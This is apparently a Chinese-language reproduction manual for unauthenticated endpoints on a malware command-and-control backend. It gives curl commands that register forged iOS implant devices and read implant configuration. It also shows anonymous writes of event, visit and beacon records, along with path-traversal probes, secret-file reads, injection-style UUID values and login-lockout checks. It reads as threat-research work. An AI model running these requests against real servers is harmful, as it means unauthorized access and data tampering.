# 恶意样本 control channel 植入端 API 全域零鉴权（复现手册）

## 0. 前置条件
- 目标 443 可达（本例域名解析到一个 VPS IP，nginx 前置 + FastAPI 上游，`/openapi.json` 标题形如 "iOS Coruna Admin API"，描述为「恶意样本 control channel 数据接收与管理后台」）。
- **零账号 / 零 Cookie / 零 Authorization / 零 Token**。
- **必须直连**：`curl -sk --noproxy '*'`；串行、间隔 ≥1s。走代理常见 TLS EOF / http 000。
- 植入端接口多为 `POST + application/json`，body 可为空对象 `{}`；`/api/access/visit` 与 `/log` 用 GET（visit 也支持 POST）。

## 1. 主判据 A：匿名把伪造设备注册进台账
UA 是唯一准入判据（服务端只校验 UA 里是否含 iOS/iPhone 特征），而 UA 由客户端自填。

```bash
H='https://<TARGET_HOST>'
IOS_UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1'

curl -sk --noproxy '*' -X POST "$H/api/device/register" \
  -A "$IOS_UA" \
  -H 'Content-Type: application/json' \
  -d '{"deviceUUID":"11111111-2222-4333-8444-555555555555"}'
```

实测回显：
```json
HTTP/2 200
{"device":"11111111222243338444555555555555","ok":true,"recorded":true}
```
说明：服务端把 UUID 去掉连字符后作为 device 键落库，`recorded:true` 表示**已写入设备台账**（不是"校验通过"）。

两个对照（必须做，用来证明 UA 才是门）：
```bash
# 去掉 iPhone UA
curl -sk --noproxy '*' -X POST "$H/api/device/register" \
  -H 'Content-Type: application/json' \
  -d '{"deviceUUID":"11111111-2222-4333-8444-555555555555"}'
# → {"device":"00000000000040008000000000000001","ok":true,"recorded":false,"reason":"invalid_ios_user_agent"}

# 非法 UUID 才被真正拒绝（有格式校验，但合法 UUID 一律放行）
# deviceUUID 取 '、../../etc/passwd、;id
# → {"ok":false,"error":"invalid_device_uuid"}
```
判据：200 + `ok:true` + `recorded:true`。只要 `recorded:true`，即已污染台账。

## 2. 主判据 B：匿名读取植入端调度配置
```bash
curl -sk --noproxy '*' -X POST "$H/api/report/deviceHeartbeat" \
  -H 'Content-Type: application/json' -d '{}'
```
实测回显（HTTP/2 200）：
```json
{"code":200,"data":{"heartbeat_time":20,"report_apps_time":18000}}
```
即植入端心跳间隔 20s、应用清单上报周期 18000s。这类「下发配置」本该只对已认证设备返回。

## 3. 主判据 C：匿名写入上报数据面
```bash
curl -sk --noproxy '*' -X POST "$H/api/report/data" \
  -H 'Content-Type: application/json' \
  -d '{"deviceUUID":"33333333-4444-4555-8666-777777777777","data":{}}'
```
实测回显：`HTTP/2 200 {"code":200,"data":{}}` —— 200 且结构正常即视为受理。

## 4. 扩面：同族植入端通道一并零凭据
以下 POST 均返回 200，body 为自研混淆 base64（示例形态 `uZa8RdfmKUPVetoPvlyVW0SLtZXBlGKdeWW1PF4mYux2f4tBhKf13UqVFAd+vwjg...`），**未解出明文，不要宣称已解密**：
```
POST /ws/c/ws/l       200 / 108B
POST /ws/s/s          200 / 108B
POST /ws/m/m          200 /  88B
POST /ws/c/ws/s       200 /  64B
POST /ws/b/c          200 /  88B
POST /ws/m/u  /ws/s/u  /ws/s/c          200
POST /tg/state        200 / 128B
POST /tg/set          200 /  88B
POST /tg/request_ticket 200 / 128B
POST /link/config/list                200
POST /api/user/get    200（GET /api/user/query 亦 200）
```
用途：确认「植入端全系列」而非单接口漏配；体积/状态码稳定即算通道可达。

## 5. 边界对照（必做，防「整站无鉴权」误判）
```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}B\n' \
  "$H/api/admin/wallets"
# → 401 46B {"detail":"登录已过期，请重新登录"}
```
本次同域以下各族**全部 401**（同形 body）：
`/api/admin/*`（26 个）、`/api/operations/*`（60+）、`/api/auth/currentUser|menus|session-status`、`/api/users`、`/api/roles`、`/api/routing/*`、`/api/dashboard/stats`、`/api/devices`。

结论：A/B/C 是**有意开在鉴权之外供设备端匿名调用**，不是整体失守。报告必须写清这一边界，否则定级与影响面会失真。

另测 `/api/auth/login` 连错 3 次 → 401 `{"detail":"用户名或密码错误"}`，无验证码 / 无锁定 / 无限流头（只做 3 次弱凭据验证，未展开字典）。

## 6. 顺手证否（同目标别再重复走）
| 尝试 | 结果 |
|---|---|
| `/stats` 任意 body 写入 | 200 但恒 `{"saved":false,"bytes":0,"parsed_ok":false,"inserted":0,"backup":"unknown/<ts>_unknown_data.bin"}`，query/header 改不动落盘路径 → **不是任意文件写入**，仅泄露内部备份命名规则 |
| 静态 catch-all 读源码 | `/main.py /app.py /config.py /settings.py /web.config` → 404/9B；`/.env /.git/config /docker-compose.yml` → 404/146B |
| 路径穿越 | `/v1/static/../../main.py` → 403 `{"detail":"Path traversal denied"}`；`/%2e%2e/main.py` → 400（nginx） |
| `/api/chain-targets?ios=18.4` 声称 darksword 可用 | `entry_point` 为空串；`/uu3_custom.js`、`/v1/uu3_custom.js`、`/v1/static/uu3_custom.js` 在 Chrome 与 iPhone18.4 UA 下均 404/384B → 18.x–26.x 当时无活体投放文件 |
| 载荷页 | `GET /v1/static/<hash>.html` → 200/51522B，atob 解出 stage1 29869B（含 2 条 MM 模块表 8309B / 12440B），未见明文端点，自研混淆 |

## 7. 判据 / 证伪
- **成立**：① 合法 UUID + iOS UA → `ok:true, recorded:true`；② 空体 heartbeat → 200 且返回 `heartbeat_time`/`report_apps_time`；③ `/api/report/data` 任意 UUID → 200；④ `/event` 任意 body → 200 `{"ok":true}`；⑤ `/api/access/visit` iPhone UA → `recorded:true`；⑥ `/log` → 200 43B GIF89a；⑦ 同时 `/api/admin/*` 与 `/api/operations/*` 保持 401。
- **证伪**：
  1) `/api/device/register` 在合法 UUID + iPhone UA 下返回 `ok:false`（或 `recorded:false` 且 reason 不是 UA）→ 本条不成立；
  2) `/api/report/deviceHeartbeat` 返回 401/403 → 配置面未开放；
  3) 全部接口都 200 且返回同一 SPA 兜底 HTML（看 `Content-Type`）→ 说明是前端 catch-all，不是真 handler，需改判。
- **常见失败原因**：走代理（改写成 403/000）；UA 用了桌面 Chrome 打 `/api/device/register`（`recorded:false`，别误判为不存在）；UUID 不是合法 8-4-4-4-12 格式（`invalid_device_uuid`）；把 `/stats` 的 `saved:false` 当成写入成功；把 `/api/access/visit` 的 `recorded:false` 判成端点不存在（它是 UA 门）。

## 8. 影响
1. **台账可被注水**：任意 UUID 批量伪造植入端身份进入设备清单、活跃统计、频道转化与运营对账口径，真实运营方会被自己的数据误导。
2. **下发配置外泄**：心跳 20s / 应用上报 18000s 等调度参数匿名可读，配合同域 `/api/chain-targets`（链调度）可还原「链调度 + 设备管理 + 上报节奏」全貌。
3. **上报面可匿名写入**：为向该体系注入污染数据提供入口（设备台账、事件流水、落地页访问记录、信标日志四类）。
4. 边界：管理读取面（admin/operations）全 401，`/ws`、`/tg` 响应体经自研位运算+字符变换混淆未解，**本轮未取得服务器权限、后台会话，也未读到钱包/订单数据**，不要在该结论上继续夸大。

## 9. 修复建议
- 植入端 API（`/api/device/register`、`/api/report/*`、`/event`、`/api/access/visit`、`/log`、`/ws/*`、`/tg/*`、`/link/config/list`、`/api/user/*`）统一纳入设备鉴权：请求携带 HMAC（时间戳 + deviceUUID + 服务端共享密钥）或 mTLS 客户端证书，拒绝无签请求。
- **禁止以 User-Agent 作为唯一准入判据**（客户端可任意伪造），UA 只能用于展示/兼容性判断。
- 注册与上报做幂等与配额（同 UUID 重复注册不新增、单 IP/单设备上报频率上限），并对异常 UUID 分布做告警。
- 心跳配置返回前校验设备已注册且签名有效，避免匿名回调即下发。

## 10. 增补（2026-11-11 二轮）：openapi 差集新发现 3 个零鉴权写入端点（`/event` · `/api/access/visit` · `/log`）

**方法（可复用）**：以 `/openapi.json` 为真值源，把全部 GET/POST 操作串行（间隔 2.05s）过一遍，用「同域 `/api/admin/*`（56 个操作）与 `/api/operations/*`（105 个操作）全部 401/46B」做对照基线，只保留「非 401、非 404、有真 JSON/GIF 响应」的操作 → 即「有意开在鉴权外的设备端面」。本家族约 189 条操作，请求成本可控。

### 10.1 POST /event —— 事件流水匿名写入（任意 body 恒受理）
```bash
curl -sk --noproxy '*' -X POST "$H/event" \
  -H 'Content-Type: application/json' \
  -d '{"type":"probe_evt","deviceUUID":"11111111-2222-4333-8444-555555555555"}'
# → HTTP/2 200, content-length: 11, {"ok":true}

# 任意结构均受理，无字段校验、无鉴权质询
curl -sk --noproxy '*' -X POST "$H/event" \
  -H 'Content-Type: application/json' -d '{"anything":{"nested":[1,2,3]}}'
# → HTTP/2 200, content-length: 11, {"ok":true}
```
判据：200 + 11B `{"ok":true}`。openapi summary 为 "Event Post"。

### 10.2 GET/POST /api/access/visit —— 访问记录匿名入库（判据是客户端自填 UA）
四档都跑，用来证明「UA 是唯一门、且完全由客户端自填」：
```bash
# ① 桌面 UA 头 + ?ua=x → 不落库
curl -sk --noproxy '*' "$H/api/access/visit?deviceUUID=11111111-2222-4333-8444-555555555555&domain=probe.invalid&ua=x"
# → 200 / 62B {"ok":true,"recorded":false,"reason":"invalid_ios_user_agent"}

# ② 换 iPhone UA 头 → 真实入库
curl -sk --noproxy '*' "$H/api/access/visit?deviceUUID=11111111-2222-4333-8444-555555555555&domain=probe2.invalid" \
  -A "$IOS_UA"
# → 200 / 27B {"ok":true,"recorded":true}

# ③ 仅改 query 里的 ua=（UA 头仍桌面）→ 同样入库，说明判据不看传输层
curl -sk --noproxy '*' "$H/api/access/visit?deviceUUID=11111111-2222-4333-8444-555555555555&domain=probe2.invalid&ua=Mozilla%2F5.0%20(iPhone%3B%20CPU%20iPhone%20OS%2017_2%20like%20Mac%20OS%20X)"
# → 200 / 27B {"ok":true,"recorded":true}

# ④ POST JSON 变体
curl -sk --noproxy '*' -X POST "$H/api/access/visit" -H 'Content-Type: application/json' \
  -d '{"deviceUUID":"11111111-2222-4333-8444-555555555555","domain":"probe.invalid","channel":"probe"}'
# → 200 / 27B {"ok":true,"recorded":true}；空 JSON → 62B recorded:false
```
判据：`recorded:true` = 访问记录实际写入业务表；`recorded:false` + `reason=invalid_ios_user_agent` 是 UA 门，不代表端点不存在。

### 10.3 GET /log —— 信标日志匿名写入，任意 s/d/sid 落 beacon_logs
```bash
curl -sk --noproxy '*' -D - -o l.gif \
  "$H/log?s=probe&d=probe.invalid&sid=probe123&v=probe&m=probe&t=1794437000"
# → 200, content-type: image/gif, content-length: 43
xxd -l 6 l.gif     # 47 49 46 38 39 61 = GIF89a（1×1 像素）
```
判据：43B 1×1 GIF 即受理；openapi 注释明确落库表为 `beacon_logs`，任意 sid / 域名 / 版本 / 机型参数均被接收。

### 10.4 对照与边界（必须写进报告）
同批 189 条 GET/POST 差集扫描：`/api/admin/*` 56 个操作非 401 计数 = 0；`/api/operations/*` 105 个操作非 401 计数 = 0；全部 401/46B `{"detail":"登录已过期，请重新登录"}`。→ 这三个端点是**有意开在鉴权外给落地页/植入端调用**，不是整体失守。

### 10.5 常见失败原因（二轮补充）
- 走代理 → TLS EOF 或响应被改写（必须 `--noproxy '*'`）。
- 把 `/api/access/visit` 的 `recorded:false` 判成「端点不存在」——它是 UA 门，换 iPhone UA 或 query `ua=`。
- 把 `/log` 的 200 当成「任意文件写入」——它只写 `beacon_logs` 业务表。
- 差集扫描请求过密 → 401/429 噪声，先降速到 ≥2s。
- 用桌面 UA 打 `/api/device/register` 会得到 `recorded:false`（同族老坑）。

### 10.6 影响（二轮补充）
落地页访问记录、事件流水、信标日志三类台账均可被匿名注水 → 设备清单、频道转化、运营对账口径失真；叠加一轮的 `/api/device/register` 与 `/api/report/data`，构成「设备台账 + 上报数据 + 事件 + 访问 + 信标」五面写入。仍属写入面缺陷（medium 级子项），未取得任何管理面读取能力、未读到钱包/订单数据。